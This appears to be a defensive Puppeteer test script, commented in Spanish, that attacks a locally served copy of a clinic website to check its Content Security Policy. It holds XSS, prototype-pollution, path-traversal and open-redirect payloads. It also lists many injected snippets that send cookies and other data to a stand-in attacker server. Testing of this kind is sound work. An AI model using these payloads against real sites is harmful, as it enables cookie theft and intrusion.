// Batería de ataques contra la web servida como GitHub Pages (sin cabeceras). Se lanza con seguridad/probar.sh.
import puppeteer from "puppeteer-core";
import fs from "node:fs";

const CHROME = "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome";
const WEB = "http://127.0.0.1:8081";
const WEB2 = "http://127.0.0.1:8082";
const EVIL = "http://127.0.0.1:8090";
const resultados = [];
const ok = (grupo, nombre, paso, detalle = "") => { resultados.push({ grupo, nombre, paso, detalle }); };

const navegador = await puppeteer.launch({ executablePath: CHROME, headless: "new", args: ["--no-first-run"] });

async function nuevaPagina({ reducido = false } = {}) {
  const p = await navegador.newPage();
  const reg = { dialogos: [], errores: [], csp: [], externas: [], consola: [] };
  p.on("dialog", async (d) => { reg.dialogos.push(d.message()); await d.dismiss(); });
  p.on("pageerror", (e) => reg.errores.push(String(e.message || e).slice(0, 160)));
  p.on("console", (m) => { if (m.type() === "error") reg.consola.push(m.text().slice(0, 200)); });
  p.on("request", (r) => { const u = r.url(); if (!u.startsWith(WEB) && !u.startsWith(WEB2) && !u.startsWith("data:") && !u.startsWith("blob:")) reg.externas.push(u); });
  await p.evaluateOnNewDocument(() => {
    window.__csp = [];
    document.addEventListener("securitypolicyviolation", (e) => window.__csp.push(e.violatedDirective + " " + (e.blockedURI || "")));
  });
  if (reducido) await p.emulateMediaFeatures([{ name: "prefers-reduced-motion", value: "reduce" }]);
  return { p, reg };
}
const espera = (ms) => new Promise((r) => setTimeout(r, ms));

// ------------------------------------------------------------------ 1. URLs maliciosas (XSS reflejado, prototipos, redirecciones)
const urls = [
  "/?q=<script>alert(1)</script>",
  "/?q=\"><img src=x onerror=alert(1)>",
  "/#<img src=x onerror=alert(1)>",
  "/#javascript:alert(1)",
  "/equipo/\"><img src=x onerror=alert(1)>",
  "/equipo/<svg onload=alert(1)>",
  "/tratamientos/javascript:alert(1)",
  "/%3Cscript%3Ealert(1)%3C/script%3E",
  "/blog/%22%3E%3Cscript%3Ealert(1)%3C%2Fscript%3E",
  "/equipo/constructor", "/equipo/__proto__", "/equipo/toString", "/equipo/hasOwnProperty", "/equipo/valueOf",
  "/tratamientos/constructor", "/tratamientos/__proto__", "/blog/constructor", "/blog/__proto__", "/blog/toString",
  "/?__proto__[contaminado]=1&constructor[prototype][contaminado]=1",
  "/#__proto__[contaminado]=1",
  "//evil.example.com", "/\\evil.example.com", "/%2F%2Fevil.example.com", "/%5Cevil.example.com",
  "/..%2f..%2f..%2fetc%2fpasswd", "/....//....//etc/passwd",
  "/aviso-legal?<svg/onload=alert(1)>", "/contacto#\"><script>alert(1)</script>",
  "/equipo/dra-angela-martin?utm_source=<script>alert(1)</script>",
  "/" + "A".repeat(5000),
];
for (const base of [WEB, WEB2]) {
  for (const u of urls) {
    const { p, reg } = await nuevaPagina({ reducido: true });
    let final = "", estado = 0;
    try { const r = await p.goto(base + u, { waitUntil: "networkidle0", timeout: 15000 }); estado = r?.status(); } catch (e) { reg.errores.push("goto " + e.message); }
    await espera(300);
    final = p.url();
    const contaminado = await p.evaluate(() => ({}).contaminado !== undefined || Object.prototype.contaminado !== undefined).catch(() => false);
    const pwned = await p.evaluate(() => window.__pwned).catch(() => undefined);
    const redirigido = !final.startsWith(base);
    const fallo = reg.dialogos.length || contaminado || pwned || redirigido || reg.errores.length;
    ok("1 · URLs maliciosas", `${base === WEB ? "A" : "B"} ${u.slice(0, 70)}`, !fallo,
      fallo ? JSON.stringify({ dialogos: reg.dialogos, contaminado, pwned, final, errores: reg.errores }) : `HTTP ${estado}`);
    await p.close();
  }
}

// ------------------------------------------------------------------ 2. Inyección simulada: si alguien lograra meter código, ¿lo para la CSP?
// Cada ataque en una página limpia. El servidor del atacante apunta lo que recibe: si llega algo, se ha filtrado.
const ATAQUES = {
  "script en línea": `const s = document.createElement("script"); s.textContent = "window.__pwned='inline'"; document.head.appendChild(s);`,
  "setTimeout con texto": `setTimeout("window.__pwned='timeout'", 0)`,
  "innerHTML con onerror": `const d = document.createElement("div"); d.innerHTML = "<img src=x onerror=\\"window.__pwned='img'\\">"; document.body.appendChild(d);`,
  "insertAdjacentHTML": `document.body.insertAdjacentHTML("beforeend", "<img src=x onerror=\\"window.__pwned='adj'\\">")`,
  "outerHTML": `document.querySelector("p").outerHTML = "<img src=x onerror=\\"window.__pwned='outer'\\">"`,
  "DOMParser + importar nodo": `const n = new DOMParser().parseFromString("<img src=x onerror=\\"window.__pwned='dp'\\">", "text/html").body.firstChild; document.body.appendChild(document.adoptNode(n));`,
  "document.write": `document.write("<img src=x onerror=\\"window.__pwned='write'\\">")`,
  "atributo onclick": `const b = document.createElement("button"); b.setAttribute("onclick", "window.__pwned='onclick'"); document.body.appendChild(b); b.click();`,
  "enlace javascript:": `const a = document.createElement("a"); a.href = "javascript:window.__pwned='jsurl'"; document.body.appendChild(a); a.click();`,
  "location = javascript:": `location.href = "javascript:window.__pwned='loc'"`,
  "iframe srcdoc con script": `const f = document.createElement("iframe"); f.srcdoc = "<script>parent.__pwned='srcdoc'<\/script>"; document.body.appendChild(f);`,
  "script externo del atacante": `const s = document.createElement("script"); s.src = "${EVIL}/evil.js?script"; document.head.appendChild(s);`,
  "script como módulo del atacante": `import("${EVIL}/evil.js?import").catch(() => {})`,
  "robar con fetch": `fetch("${EVIL}/robar?fetch=" + document.cookie).catch(() => {})`,
  "robar con XMLHttpRequest": `const x = new XMLHttpRequest(); x.open("GET", "${EVIL}/robar?xhr"); x.send();`,
  "robar con sendBeacon": `navigator.sendBeacon("${EVIL}/robar?beacon", "x")`,
  "robar con imagen": `new Image().src = "${EVIL}/robar?img"`,
  "robar con CSS background": `document.body.style.backgroundImage = "url(${EVIL}/robar?css-bg)"`,
  "robar con hoja de estilos": `const l = document.createElement("link"); l.rel = "stylesheet"; l.href = "${EVIL}/robar?css"; document.head.appendChild(l);`,
  "robar con precarga": `const l = document.createElement("link"); l.rel = "preload"; l.as = "image"; l.href = "${EVIL}/robar?preload"; document.head.appendChild(l);`,
  "robar con fuente": `new FontFace("x", "url(${EVIL}/robar?font)").load().catch(() => {})`,
  "robar con vídeo": `const v = document.createElement("video"); v.src = "${EVIL}/robar?video"; document.body.appendChild(v);`,
  "robar con WebSocket": `try { new WebSocket("ws://127.0.0.1:8090/robar?ws"); } catch (e) {}`,
  "robar con EventSource": `try { new EventSource("${EVIL}/robar?sse"); } catch (e) {}`,
  "formulario hacia el atacante": `const f = document.createElement("form"); f.action = "${EVIL}/robar?form"; f.method = "post"; document.body.appendChild(f); f.submit();`,
  "etiqueta <base> del atacante": `const b = document.createElement("base"); b.href = "${EVIL}/"; document.head.appendChild(b); window.__base = document.baseURI;`,
  "iframe del atacante": `const f = document.createElement("iframe"); f.src = "${EVIL}/robar?iframe"; document.body.appendChild(f);`,
  "object/embed": `const o = document.createElement("embed"); o.src = "${EVIL}/robar?embed"; document.body.appendChild(o);`,
  "Web Worker": `new Worker(URL.createObjectURL(new Blob(["postMessage(1)"])))`,
  "crear política Trusted Types propia": `window.trustedTypes.createPolicy("atacante", { createHTML: (x) => x })`,
  "duplicar la política de la web": `window.trustedTypes.createPolicy("dm-ld", { createScript: (x) => x })`,
  "abrir ventana con window.opener": `window.__w = window.open("${EVIL}/opener.html?popup")`,
  "meta refresh hacia el atacante": `const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = "0;url=${EVIL}/robar?refresh"; document.head.appendChild(m);`,
};
// Lo que una CSP no puede impedir por definición si alguien ya inyectó HTML (y por eso la web no tiene ningún punto de inyección):
const INEVITABLES = new Set(["abrir ventana con window.opener", "meta refresh hacia el atacante"]);
for (const [nombre, codigo] of Object.entries(ATAQUES)) {
  const { p } = await nuevaPagina({ reducido: true });
  await p.goto(WEB + "/contacto", { waitUntil: "networkidle0" });
  fs.writeFileSync("recibido.log", "");
  let error = "";
  try { await p.evaluate(codigo); } catch (e) { error = String(e.message).split("\n")[0].slice(0, 110); }
  await espera(1500);
  const pwned = await p.evaluate(() => window.__pwned || (window.__base && window.__base.includes("8090") ? "base" : "")).catch(() => "");
  const recibido = fs.readFileSync("recibido.log", "utf-8").trim();
  const fuera = !p.url().startsWith(WEB);
  const malo = !!pwned || !!recibido || fuera;
  const detalle = malo ? `ejecutado=${pwned || "no"} · el atacante recibió: ${recibido.replace(/\n/g, " | ") || "nada"} · página: ${p.url()}` : `bloqueado${error ? " (" + error + ")" : ""}`;
  ok("2 · Inyección simulada", nombre, INEVITABLES.has(nombre) ? (malo ? "info" : true) : !malo, detalle);
  await p.close();
}
for (const pg of await navegador.pages()) if (pg.url().startsWith(EVIL)) await pg.close();
// eval y compañía, desde un script real de la web (el canal de depuración del navegador se salta la CSP)
{
  const { p } = await nuevaPagina({ reducido: true });
  await p.goto("http://127.0.0.1:8083/contacto", { waitUntil: "networkidle0" });
  await espera(500);
  const r = await p.evaluate(() => window.__evalResult);
  for (const [n, v] of Object.entries(r)) ok("2 · Inyección simulada", "desde script de la página: " + n, !String(v).startsWith("EJECUTADO"), v);
  await p.close();
}

// ------------------------------------------------------------------ 3. Clickjacking: meter la web en un marco desde otro sitio
for (const [archivo, esperado] of [["marco.html", "la web se abre sola fuera del marco"], ["marco-sandbox.html", "la web se oculta"], ["marco-sinjs.html", "marco sin JavaScript"]]) {
  const { p } = await nuevaPagina({ reducido: true });
  await p.goto(`${EVIL}/${archivo}`, { waitUntil: "networkidle0", timeout: 15000 }).catch(() => {});
  await espera(1500);
  const url = p.url();
  let visible = null;
  const marco = p.frames().find((f) => f.url().startsWith(WEB));
  if (marco) visible = await marco.evaluate(() => getComputedStyle(document.documentElement).display !== "none").catch(() => "sin acceso");
  const escapado = url.startsWith(WEB);
  const paso = escapado || visible === false;
  ok("3 · Clickjacking", archivo + " (" + esperado + ")", archivo === "marco-sinjs.html" ? "info" : paso, `arriba: ${url} · web visible dentro del marco: ${visible}`);
  await p.close();
}

// ------------------------------------------------------------------ 4. Archivos que no deben verse
for (const ruta of ["/.git/config", "/.env", "/package.json", "/package-lock.json", "/src/data/sitio.js", "/scripts/prerender.mjs", "/.github/workflows/publicar.yml", "/dist-server/entry-server.js", "/node_modules/react/package.json", "/archivo.html", "/_headers", "/vite.config.js", "/README.md", "/PUBLICAR.md", "/.claude/launch.json"]) {
  const r = await fetch(WEB + ruta);
  const t = await r.text();
  const fuga = r.status === 200 && !t.includes("Esta página");
  ok("4 · Archivos privados", ruta, !fuga, `HTTP ${r.status}`);
}

// ------------------------------------------------------------------ 5. Todas las páginas: sin errores, sin avisos de la CSP, sin llamadas a terceros
const sitemap = fs.readFileSync(process.argv[2] + "/sitemap.xml", "utf-8");
const rutas = [...sitemap.matchAll(/<loc>[^<]*?(\/[^<]*)<\/loc>/g)].map((m) => new URL(m[1], WEB).pathname);
for (const base of [WEB, WEB2]) {
  for (const ruta of rutas) {
    const { p, reg } = await nuevaPagina();
    const r = await p.goto(base + ruta, { waitUntil: "networkidle0", timeout: 20000 }).catch((e) => null);
    await p.evaluate(() => window.scrollTo(0, document.body.scrollHeight)).catch(() => {});
    await espera(700);
    const csp = await p.evaluate(() => window.__csp).catch(() => ["?"]);
    const h1 = await p.evaluate(() => document.querySelector("h1")?.textContent?.trim().slice(0, 40)).catch(() => "");
    const fallo = !r || r.status() !== 200 || reg.errores.length || csp.length || reg.externas.length || reg.consola.length;
    ok("5 · Páginas", `${base === WEB ? "A" : "B"} ${ruta}`, !fallo, fallo ? JSON.stringify({ estado: r?.status(), errores: reg.errores, csp, externas: reg.externas, consola: reg.consola }) : `200 · ${h1}`);
    await p.close();
  }
}

// ------------------------------------------------------------------ 6. Que todo siga funcionando con la seguridad puesta
{
  const { p, reg } = await nuevaPagina();
  await p.setViewport({ width: 1440, height: 900 });
  await p.goto(WEB + "/", { waitUntil: "networkidle0" });
  // navegación interna (sin recargar)
  await p.click('a[href="/equipo"]').catch(() => {});
  await espera(1200);
  const enEquipo = p.url().endsWith("/equipo") && (await p.evaluate(() => document.body.innerText.includes("Mariana Gavilá")));
  ok("6 · Funciona", "navegar de la portada al equipo", enEquipo, p.url());
  // aceptar cookies → se carga el mapa de Google
  await p.goto(WEB + "/contacto", { waitUntil: "networkidle0" });
  const boton = await p.$$eval("button", (bs) => bs.findIndex((b) => /aceptar/i.test(b.textContent)));
  if (boton >= 0) { const bs = await p.$$("button"); await bs[boton].click(); }
  await espera(2500);
  const mapa = await p.evaluate(() => !!document.querySelector('iframe[src*="google"]'));
  ok("6 · Funciona", "aceptar cookies y cargar el mapa de Google", mapa, mapa ? "iframe de Google Maps cargado" : "no aparece el mapa");
  // menú móvil
  await p.setViewport({ width: 390, height: 844, isMobile: true });
  await p.goto(WEB + "/", { waitUntil: "networkidle0" });
  const enlacesWA = await p.$$eval('a[target="_blank"]', (as) => as.filter((a) => !/noopener|noreferrer/.test(a.rel)).length);
  ok("6 · Funciona", "enlaces externos protegidos con noopener", enlacesWA === 0, `${enlacesWA} sin proteger`);
  const csp = await p.evaluate(() => window.__csp);
  ok("6 · Funciona", "sin avisos de seguridad ni errores con animaciones activas", !reg.errores.length && !csp.length && !reg.consola.length, JSON.stringify({ errores: reg.errores, csp, consola: reg.consola }).slice(0, 400));
  await p.close();
}

await navegador.close();
fs.writeFileSync("resultados.json", JSON.stringify(resultados, null, 2));
const grupos = {};
for (const r of resultados) { grupos[r.grupo] ??= { pasa: 0, falla: 0, info: 0 }; grupos[r.grupo][r.paso === "info" ? "info" : r.paso ? "pasa" : "falla"]++; }
console.log(grupos);
for (const r of resultados.filter((r) => r.paso !== true)) console.log(r.paso === "info" ? "INFO " : "FALLA", r.grupo, "|", r.nombre, "|", r.detalle.slice(0, 300));
